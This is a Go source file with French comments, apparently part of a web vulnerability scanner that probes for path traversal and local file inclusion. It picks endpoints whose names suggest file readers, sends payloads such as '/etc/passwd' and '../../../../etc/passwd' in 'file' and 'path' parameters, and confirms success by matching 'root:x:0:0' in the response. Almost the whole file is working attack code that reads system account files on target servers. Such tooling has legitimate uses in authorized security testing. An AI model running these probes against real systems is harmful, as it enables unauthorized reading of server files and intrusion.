package uafr

import (
	"net/url"
	"strings"
)

// MaxCandidates borne les points d'entrée testés par cible.
const MaxCandidates = 6

type Probe struct {
	Param   string
	Payload string
}

// Probes reste court: trois essais par point d'entrée retenu.
var Probes = []Probe{
	{"file", "/etc/passwd"},
	{"path", "/etc/passwd"},
	{"file", "../../../../etc/passwd"},
}

var readerKeywords = []string{"download", "file", "read", "doc", "view", "export", "template", "page", "media"}

// Candidates retient les points d'entrée qui ressemblent à des lecteurs de fichiers.
func Candidates(endpoints []string) []string {
	out := make([]string, 0, MaxCandidates)
	seen := make(map[string]bool)
	for _, endpoint := range endpoints {
		lower := strings.ToLower(endpoint)
		match := false
		for _, keyword := range readerKeywords {
			if strings.Contains(lower, keyword) {
				match = true
				break
			}
		}
		if !match || seen[endpoint] {
			continue
		}
		seen[endpoint] = true
		out = append(out, endpoint)
		if len(out) >= MaxCandidates {
			break
		}
	}
	return out
}

// Build compose l'URL de test en préservant une éventuelle requête existante.
func Build(base *url.URL, endpoint, param, payload string) (string, error) {
	target := *base
	chemin := endpoint
	query := ""
	if index := strings.Index(chemin, "?"); index >= 0 {
		query = chemin[index+1:]
		chemin = chemin[:index]
	}
	if !strings.HasPrefix(chemin, "/") {
		chemin = "/" + chemin
	}
	target.Path = chemin
	target.RawPath = ""
	target.RawQuery = query
	if target.RawQuery != "" {
		target.RawQuery += "&"
	}
	target.RawQuery += param + "=" + url.QueryEscape(payload)
	return target.String(), nil
}

// Confirm reconnaît le contenu d'un fichier de comptes Linux.
func Confirm(body []byte) bool {
	text := string(body)
	return strings.Contains(text, "root:x:0:0") || strings.Contains(text, "root:*:0:0")
}
